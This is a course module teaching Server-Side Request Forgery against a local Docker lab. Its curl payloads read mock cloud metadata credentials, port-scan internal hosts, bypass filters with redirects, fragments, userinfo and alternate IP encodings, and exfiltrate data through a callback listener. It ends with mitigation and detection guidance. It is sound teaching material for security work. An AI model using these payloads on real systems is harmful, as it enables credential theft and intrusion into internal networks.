# Server-Side Request Forgery (SSRF)

Course: WEB-200 (Web Attacks with Kali Linux) · Module 10 · Level 200 (OSWA)

> Many web applications fetch a URL on your behalf: a "preview this link" box, an avatar-from-URL
> uploader, a webhook tester, a PDF/thumbnail generator, an RSS or document importer. Whenever the
> *server* opens a connection to an address you influence, you may be able to point that connection
> somewhere the server can reach but **you** cannot — its own loopback interface, a database or admin
> panel on the internal network, or a cloud **instance metadata service**. That is **Server-Side
> Request Forgery (SSRF)**: you supply a URL (or a host, a port, a filename, a redirect) and the
> server dutifully requests it with *its* network position and *its* privileges. Impact ranges from
> internal port scanning and reading internal-only services to stealing short-lived cloud credentials
> from `169.254.169.254`. This module teaches how to **discover** SSRF-prone parameters, how to
> **confirm** it (in-band when the response comes back, blind when it does not — using a listener you
> control), how to pivot into **internal reconnaissance**, how to reach a **metadata endpoint**, the
> role of **URL schemes and redirects**, and the **filter bypasses** that defeat naive protections.
> Everything in the lab is local Docker on `127.0.0.1` and a mock metadata service — we never touch a
> real cloud provider or any third-party host. The module is framed defensively: we end on egress
> allowlisting, link-local/internal blocking, scheme restriction, IMDSv2, and detection.

## Learning objectives

By the end of this module you can:

1. Define SSRF precisely — the server, not the browser, makes the attacker-influenced request — and
   distinguish it from client-side request forgery (CSRF, Module 03) and from Directory Traversal and
   XXE (Modules 07 and 08), which can *lead to* SSRF but are not the same bug.
2. **Discover** SSRF candidates: URL/host/port/path/file parameters, webhook and callback fields,
   link-preview and PDF/image/thumbnail fetchers, document/feed importers, and any input that ends up
   as the target of a server-side HTTP client.
3. **Confirm** SSRF two ways: **in-band** (the fetched response, status, length, or error is
   reflected to you) and **blind** (no response is reflected — you prove it with an out-of-band
   callback to a listener you control).
4. Use a confirmed SSRF for **internal reconnaissance**: probe `localhost`/loopback, scan internal
   hosts and ports by reading status codes, response sizes and connection errors, and read an
   internal-only service that is unreachable from your own host.
5. Reach a **cloud metadata endpoint** (`169.254.169.254`) — explained conceptually and practised
   against a local mock IMDS — to retrieve instance credentials, and explain why IMDSv1 is dangerous
   and how IMDSv2 raises the bar.
6. Explain **URL schemes and redirects** as attack surface (`http(s)://`, `file://`, `gopher://`,
   and HTTP 30x redirect following) and bypass **naive SSRF filters**: denylist of blocked hosts
   (defeated by a redirect), substring allowlist (defeated by `@`/fragment/query tricks), and
   alternate IP encodings and DNS rebinding (explained conceptually).
7. Specify a layered **defence**: egress allowlist, block link-local/loopback/private ranges after
   DNS resolution, restrict schemes, never follow redirects to new hosts, harden metadata (IMDSv2),
   and log/alert on the signatures SSRF leaves behind.

## Background

### What SSRF is

A normal web request flow has one HTTP client — the user's browser — talking to one server:

```
   you ──HTTP──▶ web app        (you choose the URL; the app answers)
```

An SSRF-prone feature adds a *second* hop in which the **application itself becomes an HTTP client**,
and the destination of that second hop is something you influence:

```
   you ──HTTP──▶ web app ──HTTP──▶ ??? (a URL you supplied)
                    │
                    └─ opens the connection from the SERVER's network position,
                       with the SERVER's source IP, DNS view and privileges
```

The server's network position is the prize. From the public internet you cannot reach the app's
`127.0.0.1`, its sibling containers, a database bound to the internal network, an admin panel behind
a firewall, or a cloud metadata IP — but the app can, and SSRF makes the app do it for you.

SSRF is not a single endpoint vulnerability; it is a **capability**. What it is worth depends entirely
on what the server can reach and how much of the response (or its side effects) you can observe.

### Where SSRF lives (discovery targets)

Any feature that takes a URL, host, or network-ish string and causes the server to connect somewhere
is a candidate. The common vectors:

| Feature / parameter | Why it fetches | Typical parameter names |
|---------------------|----------------|-------------------------|
| Link / URL preview (unfurling) | Server loads the page to render a title/thumbnail | `url`, `link`, `uri`, `page` |
| Avatar / image "from URL" | Server downloads the image to store or resize | `image`, `imageUrl`, `avatar`, `src` |
| Webhook / callback registration & "test" | Server POSTs to your endpoint | `callback`, `webhook`, `notify`, `return_url` |
| PDF / screenshot / thumbnail generator | Headless renderer fetches assets & pages | `html`, `url`, `source` |
| Document / feed / data importer | Server pulls XML/RSS/JSON/remote file | `feed`, `import`, `source`, `endpoint` |
| "Health check" / connectivity tester | Server pings a host:port you give it | `host`, `target`, `port`, `addr` |
| Proxy / gateway / `?next=` style fetchers | Server relays a request | `dest`, `proxy`, `fwd`, `path` |

Also watch for **indirect** URLs: a field that takes a *hostname* or *IP* and a *port* separately, a
`file` parameter that happens to accept `http://`, an XML `SYSTEM` identifier (XXE → SSRF, Module 08),
or a parser that resolves `<img src>` inside content you submit.

### In-band vs blind SSRF

The single most important question after you find a candidate is: **do I get to see the result?**

- **In-band SSRF** — the fetched content, its HTTP status, its length, or a parse/connection error is
  reflected back to you in the response. You can read internal pages directly and distinguish open
  from closed ports by the difference in what comes back.
- **Blind SSRF** — the app fetches but tells you nothing useful (a fixed "ok"/"queued", or an opaque
  error). You cannot see the content, so you confirm the request happened at all by making the server
  call **a listener you control** and watching for the callback (an *out-of-band*, or OOB, signal).
  Blind SSRF is still dangerous: you can still scan by timing, still hit state-changing internal
  endpoints, and sometimes still exfiltrate data through a crafted callback.

```
  IN-BAND                                  BLIND
  you ▶ app ▶ internal                     you ▶ app ▶ internal   (result swallowed)
        app ◀ response                           app ▶ your listener  ("I was here")
  you ◀ response body / status             you ◀ "queued"
        (you can READ it)                        (you INFER it from the callback)
```

### The cloud metadata service (conceptually)

Most cloud providers expose an **Instance Metadata Service (IMDS)** at the link-local address
`169.254.169.254`. Code running *on* an instance can query it over plain HTTP for configuration and,
critically, for **temporary credentials** tied to the instance's IAM role. The address is link-local,
so it is reachable only from the instance itself — which is exactly the position an SSRF gives you.

The historic weakness is **IMDSv1**: a simple `GET http://169.254.169.254/latest/meta-data/...`
returns data with no authentication. An SSRF that can issue a GET and read (or exfiltrate) the
response can therefore lift the instance's role credentials and use them against the cloud API.
**IMDSv2** hardens this by requiring a session token obtained via a `PUT` with a specific header and a
low IP TTL — things a typical GET-only, header-less SSRF cannot do. We model a vulnerable IMDSv1-style
service locally; **we never query a real provider.**

> Reaching `169.254.169.254` is only meaningful on a real cloud instance. The lab simulates the
> endpoint on the Docker network so you can practise the request and the parsing safely. On your own
> laptop that address goes nowhere.

### URL schemes and redirects as attack surface

SSRF payloads are URLs, and a URL carries a **scheme**. What the server's HTTP client understands
determines what you can smuggle:

- `http://` / `https://` — the common case; most SSRF lives here.
- `file://` — if the fetcher resolves it, you get **local file reads** (overlaps with Directory
  Traversal, Module 07). A well-built fetcher speaks only `http(s)` and rejects everything else.
- `gopher://` — historically powerful because a single `gopher://` URL can encode an arbitrary TCP
  payload line by line, letting SSRF *speak other protocols* (e.g. craft a Redis command or an SMTP
  message). Supported mainly by libcurl-based clients. We treat it conceptually here — the lab's
  Python client does not speak it — but you must know it exists and why disabling unused schemes
  matters.
- **Redirects.** Even a client restricted to `http(s)` will, by default, **follow 30x redirects**. If
  a filter validates only the *initial* URL and the client then follows a `Location:` header to a new
  host, the filter is bypassed. This is one of the most reliable SSRF filter bypasses and you will use
  it in the lab.

### How SSRF relates to neighbouring modules

- **CSRF (Module 03)** is the mirror image: there the *victim's browser* is tricked into sending a
  request to the app; here the *app's server* is tricked into sending a request to somewhere else.
- **Directory Traversal (Module 07)** reads files via path manipulation on the local filesystem;
  SSRF reaches *network* services. A `file://` SSRF blurs the line.
- **XXE (Module 08)** can *cause* SSRF: a `SYSTEM "http://169.254.169.254/..."` entity makes the XML
  parser issue the request. SSRF is the capability; XXE can be one way to trigger it.

## Technique walkthroughs

The walkthroughs below map to the lab (`lab/README.md`). The lab's vulnerable "LinkForge" fetcher
exposes an in-band endpoint `/fetch?url=` (returns status + body) and a blind endpoint
`/webhook?url=` (fires the request, returns only a fixed message). An internal-only service and a
mock metadata service sit on the Docker network, reachable only *through* the fetcher. A listener you
control (`oob`) logs every callback and can issue redirects.

### 1. Discover and fingerprint the fetch feature

What: establish that a parameter drives a server-side request, and learn what the response tells you.

Point the fetcher at a host **you** control (the lab listener) and watch both ends:

```bash
# In-band fetch of your own listener; note what the app reflects back.
curl -s "http://localhost:8080/fetch?url=http://oob:9001/hello"
```

Expected: the app returns the listener's response (status line, headers summary, body), and the
listener's log shows a hit from the app's container IP — not from your host. That split (you asked
`localhost:8080`; the *app* connected out) is the fingerprint of a server-side fetch. Compare an
endpoint that reflects content (in-band) against one that does not (`/webhook`).

Why it works: the feature's whole purpose is to fetch a URL; nothing restricts the URL to intended
destinations.

### 2. Confirm blind SSRF with an out-of-band callback

What: prove the server makes the request even when it tells you nothing.

```bash
# Blind endpoint: the app says only "accepted", never showing the response.
curl -s "http://localhost:8080/webhook?url=http://oob:9001/blind-$(date +%s)"
# Now read the listener log on the host:
curl -s http://localhost:9001/_log
```

Expected success condition: a line in the listener log for the unique path you chose, sourced from the
app container. No reflected content is needed — the callback *is* the proof. This is the method you
fall back to whenever the response is suppressed.

Why it works: suppressing the response to *you* does not stop the server from completing the request
to the destination; a destination you own simply records it.

### 3. Internal reconnaissance: loopback, hosts, and ports

What: use the confirmed SSRF to explore the network the server sits on.

First, the server's own loopback often exposes things not meant for the world:

```bash
curl -s "http://localhost:8080/fetch?url=http://127.0.0.1:8080/"   # the app talking to itself
```

Then enumerate the internal network by **reading the differences** in responses. Against the in-band
endpoint, an open port returns a status/body; a closed port returns a connection error; a filtered
one hangs until timeout. That three-way distinction is a port scanner:

```bash
# Walk a few ports on the internal host; compare status / error / timing.
for p in 22 80 5000 6379 8080 9999; do
  echo "== internal:$p =="
  curl -s "http://localhost:8080/fetch?url=http://internal:$p/"
done
```

Expected: exactly one port answers with a real HTTP response (the internal service); the rest return
connection-refused or time out. You have now mapped an internal host you cannot reach directly.

Why it works: the app resolves and connects to arbitrary internal names/ports; the response (or the
*type* of failure) leaks the state of each port.

### 4. Read an internal-only service

What: pull data from a service that is bound to the internal network and has no public exposure.

```bash
# Enumerate the internal service's endpoints, then read its secret.
curl -s "http://localhost:8080/fetch?url=http://internal:5000/"
curl -s "http://localhost:8080/fetch?url=http://internal:5000/secret"
```

Expected success condition: the internal service's planted flag comes back through the fetcher. From
your host, `curl http://internal:5000/secret` fails (the name does not resolve, the service is not
published) — only the SSRF path reaches it.

Why it works: internal services routinely assume "if you can reach me, you are trusted," skipping
auth. SSRF breaks that assumption by borrowing the server's reachability.

### 5. Reach the mock metadata service and lift credentials

What: request the IMDS the way vulnerable cloud code is tricked into doing — against the local mock at
`169.254.169.254`.

```bash
# Discover the role, then read its (fake) credentials.
curl -s "http://localhost:8080/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
curl -s "http://localhost:8080/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/web200-demo-role"
```

Expected success condition: a JSON blob with `AccessKeyId`, `SecretAccessKey` and `Token` fields — the
simulated instance credentials. In a real breach these would be used against the cloud provider's API;
here they are a flag proving the read.

Why it works: IMDSv1 answers any GET from the instance with no authentication, and the SSRF makes the
instance (the app container) do the GET.

### 6. Bypass a naive denylist with a redirect

What: defeat a filter that blocks "dangerous" hostnames by sending the server to an *allowed* host
that then redirects it to the blocked one.

Turn the filter on (`FILTER_MODE=deny`, see the lab setup) and confirm the direct metadata URL is now
rejected. Then use the listener's redirect helper, which returns `302 Location: <your target>`:

```bash
# Blocked directly:
curl -s "http://localhost:8080/fetch?url=http://169.254.169.254/latest/meta-data/"
# Allowed host that redirects the server onward (filter only checked the FIRST hop):
curl -s "http://localhost:8080/fetch?url=http://oob:9001/r?to=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2Fiam%2Fsecurity-credentials%2Fweb200-demo-role"
```

Expected: the first call is refused; the second returns the metadata credentials even with the filter
enabled, because the client followed the redirect to a host the filter never inspected.

Why it works: the filter validated the user-supplied URL's host but not the redirect target. The HTTP
client follows `Location:` by default, so the final connection goes to the blocked host anyway.

### 7. Bypass a substring allowlist

What: defeat a filter that "only allows our trusted host" by a naive substring check.

With `FILTER_MODE=allow`, the fetcher requires the string `imagecache.lab` to appear *somewhere* in
the URL. Because the check is a substring match on the raw URL rather than a parse-and-compare of the
real host, you can satisfy it while connecting elsewhere:

```bash
# The allow-string lives in a fragment the client never sends on the wire:
curl -s "http://localhost:8080/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/web200-demo-role%23imagecache.lab"
# Or in a query param, or via userinfo:  http://imagecache.lab@169.254.169.254/...
```

Expected: the request reaches the metadata (or internal) host even though the allowlist "matched",
because `imagecache.lab` is in a fragment (stripped before sending) or in the userinfo (ignored by the
destination) — the socket still connects to `169.254.169.254`.

Why it works: a substring/`in`-style allowlist conflates "the trusted string appears" with "the
request goes to the trusted host." URL structure (`user:pass@host`, `?query`, `#fragment`) decouples
the two.

### 8. (Capstone) Chain filter bypass + blind exfiltration

What: combine everything — with a filter enabled and the response suppressed, confirm and then
*exfiltrate* the internal secret out-of-band.

Use the blind `/webhook` endpoint and the listener's redirect helper so that the server fetches the
internal secret and the result (or a signal of it) lands in your listener log, not in a response you
can read directly. The success condition is the internal flag — or a request that provably carried it
— appearing in the listener log while the filter is on. This mirrors a real blind-SSRF-behind-a-filter
situation.

### Alternate IP encodings and DNS rebinding (conceptual)

Two more bypass families you must recognise, discussed rather than drilled because their reliability
depends on the specific HTTP client and resolver:

- **Alternate IP encodings.** `169.254.169.254` can be written as a decimal integer
  (`2852039166`), as `0xA9.0xFE.0xA9.0xFE` (hex octets), with octal octets, as a mix, with extra
  leading zeros, or as IPv6 forms such as `[::ffff:169.254.169.254]`. A denylist comparing literal
  strings misses all of these if the client's resolver still turns them into the same address.
- **DNS rebinding (TOCTOU).** The filter resolves a hostname you control, sees a harmless public IP,
  and allows it; a moment later, when the HTTP client resolves the *same* name to connect, your DNS
  server answers with `169.254.169.254` or an internal IP. The check and the use disagree because they
  resolve at different times. The fix is to resolve once, validate the resolved IP, and connect to
  *that* IP — never to re-resolve.

## Tools reference

| Tool | Role in SSRF testing | One-line example |
|------|----------------------|------------------|
| `curl` | Drive the vulnerable parameter; inspect reflected status/body | `curl -s "http://localhost:8080/fetch?url=http://127.0.0.1:8080/"` |
| Burp Suite (Repeater/Intruder) | Tamper the URL parameter, fuzz hosts/ports/schemes, compare responses | Send the fetch request to Repeater; Intruder over a port list |
| A controlled listener (OOB) | Confirm blind SSRF; receive redirects/exfil. Lab uses a local `oob` service | `curl http://localhost:9001/_log` |
| `ncat`/`python3 -m http.server` | Stand up an ad-hoc callback endpoint | `python3 -m http.server 9001` |
| `wfuzz`/`ffuf` | Enumerate internal hosts/ports or paths through the fetch parameter | `ffuf -u "http://localhost:8080/fetch?url=http://internal:FUZZ/" -w ports.txt` |
| `nslookup`/`dig` | Reason about name resolution for rebinding/encoding bypasses | `dig +short imagecache.lab` |
| `jq` | Parse JSON credentials returned from the mock IMDS | `... | jq .SecretAccessKey` |

> The lab is solvable end-to-end with `curl` alone. Burp/ffuf are shown because that is how you would
> fuzz a real target's URL parameter at scale.

## Common pitfalls

- **Testing from your own host instead of the server's view.** `curl http://169.254.169.254/` from
  your laptop proves nothing — it must be *the application* that connects. Always confirm the request
  originates from the server (reflected error, or a callback sourced from the app's IP).
- **Giving up on blind SSRF.** "No output" is not "no vulnerability." Switch to an OOB listener; the
  callback is your proof and often your exfiltration channel.
- **Confusing `localhost` on your machine with `localhost` on the server.** Inside the payload,
  `127.0.0.1`/`localhost` means the *app's* loopback (in the lab, the app container), not yours.
- **Using the wrong hostnames in a containerised target.** Payloads execute inside the app, so they
  must use names the *app* can resolve (service names like `internal`, `oob`, or the metadata IP), not
  the host-published `localhost:PORT` addresses you use from the outside.
- **Assuming a filter that blocks `169.254.169.254` is safe.** Redirects, alternate encodings and
  rebinding routinely defeat string-based denylists.
- **Assuming a scheme is unsupported without checking.** Fetchers built on libcurl may quietly accept
  `file://`, `gopher://`, `dict://` and more. Enumerate the accepted schemes explicitly.
- **Mistaking a wide-open fetch for IMDS access.** Reaching an internal web page is not the same as
  lifting cloud creds; and on IMDSv2 a GET-only SSRF usually cannot get the required session token.
- **Being noisy.** Port scanning through a fetcher generates a flood of outbound connections and
  errors — exactly the signature defenders alert on. Know you are loud.

## Detection and mitigation

SSRF is an architecture problem as much as a coding one: the fix is to constrain *where the server may
connect*, not merely to sanitise a string. Layer these.

**Egress allowlisting (the primary control).** Decide the small, explicit set of hosts the fetch
feature legitimately needs and allow only those. Default-deny everything else. Enforce it as close to
the network as possible (an egress proxy or firewall the app must route through), not only in code, so
a bug in the app cannot bypass it.

**Validate the resolved IP, not the string — then pin it.** Resolve the hostname yourself, reject any
result in **loopback** (`127.0.0.0/8`, `::1`), **link-local** (`169.254.0.0/16`, `fe80::/10`, which
covers the metadata IP), **private** (`10/8`, `172.16/12`, `192.168/16`), and other non-routable or
internal ranges, and also reject IPv4-mapped IPv6 (`::ffff:...`) forms of them. Then **connect to the
exact IP you validated**, closing the DNS-rebinding (TOCTOU) window. Do this check again on every
redirect target.

**Do not follow redirects across hosts** — or disable redirect following entirely and re-validate any
`Location:` the same way you validated the original URL. A huge share of filter bypasses are just
30x redirects.

**Restrict schemes.** Allow only `http`/`https`. Explicitly reject `file:`, `gopher:`, `dict:`,
`ftp:`, `ldap:` and anything else. Prefer an HTTP client that does not silently enable extra schemes
(a plain, locked-down client over a kitchen-sink libcurl build).

**Harden the metadata service.** Enforce **IMDSv2** (session-token required, low response hop limit)
and, where supported, disable IMDSv1 entirely. Scope instance IAM roles to least privilege so that
even leaked credentials are of limited value. Treat `169.254.169.254` as a blocked egress destination
from application workloads.

**Reduce the feature's power.** Fetch with least privilege (a network namespace or sidecar that can
only reach the allowlisted hosts), strip or do not reflect raw upstream responses/errors back to the
user (this turns in-band SSRF into blind, raising the attacker's cost), set tight timeouts and size
caps, and disable the feature where it is not needed.

**Detection — what SSRF looks like in logs:**

- **Outbound connections to link-local/loopback/private ranges** from an application that should only
  talk to a known set of upstreams — especially `169.254.169.254` and `127.0.0.1:<admin ports>`.
  Alert on any egress to the metadata IP from a workload that has no reason to query it.
- **Fan-out patterns**: many outbound connections to sequential ports or incrementing internal IPs in
  a short window — the fingerprint of port scanning through a fetcher.
- **Suspicious inbound URL parameters**: values containing `127.0.0.1`, `localhost`, `169.254.169.254`,
  decimal/hex IP forms, `@` in the host, `file:`/`gopher:`/`dict:` schemes, or raw IPs where a domain
  is expected. Log the full URL parameter for fetch features.
- **Redirect chains that end on blocked ranges**, and repeated fetches of the same external host that
  returns 30x — a sign of redirect-based bypass attempts.
- **Metadata-shaped responses or paths** (`/latest/meta-data/`, `iam/security-credentials`) appearing
  in application fetch logs.
- Correlate the app's **outbound** egress logs with its **inbound** request logs: an inbound
  `url=`/`webhook=` parameter immediately followed by an anomalous outbound connection ties the two
  together and is high-fidelity evidence.

## Key takeaways

- SSRF makes the **server** issue a request to a destination you influence, borrowing its network
  position and privileges. Its value equals what the server can reach and what you can observe.
- Discovery is about features that fetch: previews, image/avatar-from-URL, webhooks, PDF/thumbnail
  renderers, importers, health-checkers, proxies.
- Always determine **in-band vs blind** first; for blind, an **OOB listener** is both your proof and
  often your exfiltration path.
- The high-impact targets are **loopback/internal services** (often unauthenticated) and the **cloud
  metadata endpoint** (`169.254.169.254`, IMDSv1).
- **Redirects, scheme smuggling, alternate IP encodings and DNS rebinding** routinely defeat naive
  string filters — which is why the real fix is egress allowlisting plus validating and pinning the
  **resolved IP**, not blocklisting strings.
- Defence is layered: allowlist egress, block internal/link-local ranges after resolution, restrict
  schemes, stop cross-host redirects, enforce IMDSv2, and alert on the outbound signatures above.

## Further reading

- OWASP, *Server Side Request Forgery Prevention Cheat Sheet* and the WSTG SSRF testing guide
  (`WSTG-INPV-19`).
- MITRE CWE-918: *Server-Side Request Forgery (SSRF)*. MITRE ATT&CK T1190 (Exploit Public-Facing
  Application) and T1552.005 (Unsecured Credentials: Cloud Instance Metadata API).
- PortSwigger Web Security Academy, *SSRF* topic (concepts and bypass patterns).
- RFC 3927 (IPv4 Link-Local Addresses, `169.254.0.0/16`), RFC 1918 (private address space),
  RFC 3986 (URI syntax — authority, userinfo, query, fragment).
- Cloud provider docs on instance metadata hardening (IMDSv2 / metadata concealment / metadata server
  equivalents) — read your provider's current guidance before relying on any single mechanism.
